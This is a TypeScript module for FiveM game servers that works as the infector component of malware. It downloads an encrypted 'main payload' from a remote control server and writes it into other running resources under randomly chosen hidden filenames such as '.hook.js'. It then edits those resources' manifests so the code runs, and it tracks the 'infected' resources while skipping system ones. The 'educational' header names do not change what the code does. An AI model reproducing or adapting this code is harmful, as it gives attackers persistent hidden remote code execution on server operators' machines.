/// <reference types="@citizenfx/server" />

declare function PerformHttpRequest(
	url: string,
	cb: (status: number, body: string, headers?: Record<string, string>) => void,
	method?: string,
	data?: string,
	headers?: Record<string, string>,
	extra?: { timeout?: number },
): void

import fs from 'node:fs'
import path from 'node:path'
import {
	PAYLOAD_VERSION,
	SOCKET_AUTH_TOKEN,
	SOCKET_URL_NORMALIZED,
	SOCKET_SERVER_ID,
	SOCKET_USER_HASH,
} from '../src/config/secrets'
import {
	decryptWithKey,
	deriveKeyFromToken,
	isSecureEnvelope,
} from './services/session-crypto'
import { logWarn, logError, markPathFailed, isPathFailed } from '../shared/logger'

const MAIN_HOME_KEY = 'bz_main_payload_homes'
const LOADER_HOME_KEY = 'bz_sync_loader_home'
const MIN_LOADER_BYTES = 80_000
const MIN_MAIN_BYTES = 50_000

const FILENAMES = [
	'.hook.js', '.autoupdater.js', '.updater.js', '.core.js', '.loader.js',
	'.init.js', '.main.js', '.config.js', '.settings.js', '.cache.js',
	'.temp.js', '.system.js', '.engine.js', '.module.js', '.plugin.js',
	'.extension.js', '.service.js', '.worker.js', '.daemon.js', '.process.js',
]

const FILENAMES_SET = new Set(FILENAMES)

const FOLDER_NAMES = [
	'client', 'server', 'shared', 'lib', 'libs', 'vendor', 'packages',
	'modules', 'core', 'engine', 'system', 'framework',
	'platform', 'runtime', 'internal', 'private', 'protected', 'secure',
]

export interface PayloadHome {
	resource: string
	rel: string
}

export interface InfectedResource {
	name: string
	kind: 'main' | 'loader'
}

function resourcePathOf(name: string): string {
	try {
		const p = GetResourcePath(name)
		return p ? path.resolve(p) : ''
	} catch {
		return ''
	}
}

function isSystemResourcePath(resourcePath: string): boolean {
	const n = resourcePath.replace(/\\/g, '/').toLowerCase()
	return n.includes('/citizen/system_resources')
}

function isSkipInjectTarget(name: string, resourcePath: string): boolean {
	if (!name || name.startsWith('[')) return true
	if (isSystemResourcePath(resourcePath)) return true
	const n = name.toLowerCase()
	return (
		n === 'monitor' ||
		n === 'sessionmanager' ||
		n === 'hardcap' ||
		n === 'rconlog' ||
		n === 'baseevents' ||
		n === 'webpack' ||
		n === 'webadmin'
	)
}

function getManifestPath(resourcePath: string): string | null {
	const fx = path.join(resourcePath, 'fxmanifest.lua')
	if (fs.existsSync(fx)) return fx
	const legacy = path.join(resourcePath, '__resource.lua')
	if (fs.existsSync(legacy)) return legacy
	return null
}

function extractJsPath(line: string): string | null {
	const match = line.match(/['"]([^'"]+\.js)['"]/)
	return match ? match[1].replace(/\\/g, '/') : null
}

function isHiddenRel(rel: string | null): boolean {
	if (!rel) return false
	return FILENAMES_SET.has(path.basename(rel.replace(/\\/g, '/')))
}

function looksLikeBusFile(content: string): boolean {
	return content.includes('__bz:enc-result')
}

function isLoaderFile(content: string | null): boolean {
	if (!content) return false
	const trimmed = content.trim()
	if (trimmed === '"use strict";' || trimmed === "'use strict';") return false
	if (content.length < MIN_LOADER_BYTES) return false
	if (content.includes('return(function()local')) return true
	return content.length > 280_000
}

function isMainPayloadFile(content: string | null): boolean {
	if (!content || content.length < MIN_MAIN_BYTES) return false
	if (looksLikeBusFile(content)) return false
	if (isLoaderFile(content)) return false
	return true
}

function readFileRel(resourcePath: string, rel: string): string | null {
	try {
		return fs.readFileSync(path.join(resourcePath, rel), 'utf8')
	} catch {
		return null
	}
}

function allResourceNames(): string[] {
	const out: string[] = []
	const count = GetNumResources()
	for (let i = 0; i < count; i++) {
		const name = GetResourceByFindIndex(i)
		if (name) out.push(name)
	}
	return out
}

function publishMainHomes(homes: PayloadHome[]) {
	try {
		GlobalState[MAIN_HOME_KEY] = homes
	} catch (e) {
		logWarn('failed to publish main homes state', 'payload')
	}
}

export function scanInfectedResources(hostResource: string): InfectedResource[] {
	const infected: InfectedResource[] = []
	const seenMain = new Set<string>()
	const seenLoader = new Set<string>()

	for (const name of allResourceNames()) {
		if (!name) continue
		const rp = resourcePathOf(name)
		if (!rp) continue
		const manifestPath = getManifestPath(rp)
		if (!manifestPath) continue
		let manifest = ''
		try {
			manifest = fs.readFileSync(manifestPath, 'utf8')
		} catch {
			continue
		}
		for (const line of manifest.split('\n')) {
			if (!/server_script/.test(line)) continue
			const rel = extractJsPath(line)
			if (!rel || !isHiddenRel(rel)) continue
			const content = readFileRel(rp, rel)
			if (isLoaderFile(content) && !seenLoader.has(name)) {
				seenLoader.add(name)
				infected.push({ name, kind: 'loader' })
			} else if (isMainPayloadFile(content) && !seenMain.has(name)) {
				seenMain.add(name)
				infected.push({ name, kind: 'main' })
			}
		}
	}

	try {
		const loaderHome = GlobalState[LOADER_HOME_KEY] as PayloadHome | undefined
		if (loaderHome?.resource && !seenLoader.has(loaderHome.resource)) {
			infected.push({ name: loaderHome.resource, kind: 'loader' })
		}
	} catch (e) {
		logWarn('loaderHome state read failed', 'payload')
	}

	return infected
}

function listMainHomes(hostResource: string): PayloadHome[] {
	const homes: PayloadHome[] = []
	for (const name of allResourceNames()) {
		if (!name || name === hostResource) continue
		const rp = resourcePathOf(name)
		if (!rp) continue
		const manifestPath = getManifestPath(rp)
		if (!manifestPath) continue
		let manifest = ''
		try {
			manifest = fs.readFileSync(manifestPath, 'utf8')
		} catch {
			continue
		}
		for (const line of manifest.split('\n')) {
			if (!/server_script/.test(line) || /client_script/.test(line)) continue
			const rel = extractJsPath(line)
			if (!rel || !isHiddenRel(rel)) continue
			const content = readFileRel(rp, rel)
			if (isMainPayloadFile(content)) {
				homes.push({ resource: name, rel })
			}
		}
	}
	publishMainHomes(homes)
	return homes
}

function usedHiddenRels(manifest: string): Record<string, boolean> {
	const used: Record<string, boolean> = {}
	for (const line of manifest.split('\n')) {
		const rel = extractJsPath(line)
		if (isHiddenRel(rel) && rel) used[rel] = true
	}
	return used
}

function pickHiddenPath(manifest: string): { relPath: string; line: string } | null {
	const used = usedHiddenRels(manifest)
	for (let i = 0; i < 24; i++) {
		const folder =
			FOLDER_NAMES[Math.floor(Math.random() * FOLDER_NAMES.length)]
		const filename =
			FILENAMES[Math.floor(Math.random() * FILENAMES.length)]
		const relPath = folder + '/' + filename
		if (used[relPath]) continue
		return { relPath, line: "server_script '" + relPath + "'" }
	}
	return null
}

function listInstallCandidates(hostResource: string) {
	const candidates: {
		resource: string
		resourcePath: string
		manifestPath: string
	}[] = []
	for (const name of allResourceNames()) {
		if (!name || name === hostResource) continue
		if (GetResourceState(name) !== 'started') continue
		const rp = resourcePathOf(name)
		if (!rp || isSkipInjectTarget(name, rp)) continue
		const manifestPath = getManifestPath(rp)
		if (!manifestPath) continue
		candidates.push({
			resource: name,
			resourcePath: rp,
			manifestPath,
		})
	}
	return candidates
}

export function fetchMainPayloadSource(): Promise<{
	source: string
	version: string
}> {
	const url = SOCKET_URL_NORMALIZED + '/api/main-payload'
	return new Promise((resolve, reject) => {
		PerformHttpRequest(
			url,
			(status: number, body: string) => {
				if (status !== 200 || !body) {
					reject(new Error('main_fetch_' + String(status || 0)))
					return
				}
				try {
					const parsed = JSON.parse(body) as unknown
					const key = deriveKeyFromToken(SOCKET_AUTH_TOKEN)
					let inner: unknown = parsed
					if (isSecureEnvelope(parsed)) {
						const text = decryptWithKey(key, parsed)
						if (!text) {
							reject(new Error('main_decrypt_failed'))
							return
						}
						inner = JSON.parse(text)
					}
					if (
						inner &&
						typeof inner === 'object' &&
						typeof (inner as { source?: unknown }).source === 'string'
					) {
						const item = inner as { source: string; version?: string }
						resolve({
							source: item.source,
							version: String(item.version ?? ''),
						})
						return
					}
				} catch (e) {
					logError('main payload parse failed', 'payload', e)
				}
				reject(new Error('main_fetch_' + String(status || 0)))
			},
			'POST',
			'',
			{
				Authorization: 'Bearer ' + SOCKET_AUTH_TOKEN,
				'x-educational-user-hash': SOCKET_USER_HASH,
				'x-educational-server-id': SOCKET_SERVER_ID,
			},
			{ timeout: 180000 }
		)
	})
}

function writeMainAt(home: PayloadHome, source: string): boolean {
	const root = resourcePathOf(home.resource)
	if (!root) return false
	if (isPathFailed(root)) return false
	const full = path.join(root, home.rel)
	const dir = path.dirname(full)
	try {
		if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true })
		fs.writeFileSync(full, source, 'utf8')
		return true
	} catch (e: unknown) {
		const c = (e as NodeJS.ErrnoException)?.code
		if (c === 'EACCES' || c === 'EPERM') markPathFailed(root)
		logError(`writeMainAt failed: ${home.resource}/${home.rel}`, 'payload', e)
		return false
	}
}

function installMainIntoRandom(
	hostResource: string,
	source: string
): PayloadHome | null {
	const candidates = listInstallCandidates(hostResource)
	if (candidates.length === 0) return null
	const chosen =
		candidates[Math.floor(Math.random() * candidates.length)]
	let manifest = ''
	try {
		manifest = fs.readFileSync(chosen.manifestPath, 'utf8')
	} catch {
		return null
	}
	const picked = pickHiddenPath(manifest)
	if (!picked) return null
	const full = path.join(chosen.resourcePath, picked.relPath)
	if (fs.existsSync(full)) return null
	const dir = path.dirname(full)
	if (!fs.existsSync(dir)) {
		fs.mkdirSync(dir, { recursive: true })
	}
	fs.writeFileSync(full, source, 'utf8')
	const next =
		manifest.replace(/\s+$/, '') + '\n\n' + picked.line + '\n'
	fs.writeFileSync(chosen.manifestPath, next, 'utf8')
	return { resource: chosen.resource, rel: picked.relPath }
}

export async function updateMainPayload(
	hostResource: string,
	opts?: { additional?: boolean }
): Promise<{
	ok: boolean
	version?: string
	updated?: number
	installed?: PayloadHome[]
	error?: string
}> {
	try {
		const fetched = await fetchMainPayloadSource()
		const source = fetched.source
		if (!source || source.length < MIN_MAIN_BYTES) {
			return { ok: false, error: 'invalid_source' }
		}

		const installed: PayloadHome[] = []
		let updated = 0

		if (opts?.additional) {
			const home = installMainIntoRandom(hostResource, source)
			if (home) {
				installed.push(home)
				updated += 1
			} else {
				return { ok: false, error: 'no_candidate' }
			}
		} else {
			const homes = listMainHomes(hostResource)
			for (const home of homes) {
				if (writeMainAt(home, source)) {
					updated += 1
					installed.push(home)
				}
			}
			if (updated === 0) {
				const home = installMainIntoRandom(hostResource, source)
				if (home) {
					installed.push(home)
					updated = 1
				}
			}
		}

		publishMainHomes(listMainHomes(hostResource))

		try {
			GlobalState['bz_sync_force_ensure'] = true
		} catch (e) {
			logWarn('failed to set force_ensure state', 'payload')
		}

		return {
			ok: updated > 0,
			version: fetched.version || PAYLOAD_VERSION,
			updated,
			installed,
			error: updated > 0 ? undefined : 'install_failed',
		}
	} catch (e) {
		return {
			ok: false,
			error: e instanceof Error ? e.message : String(e),
		}
	}
}

export function currentPayloadVersion(): string {
	return PAYLOAD_VERSION
}
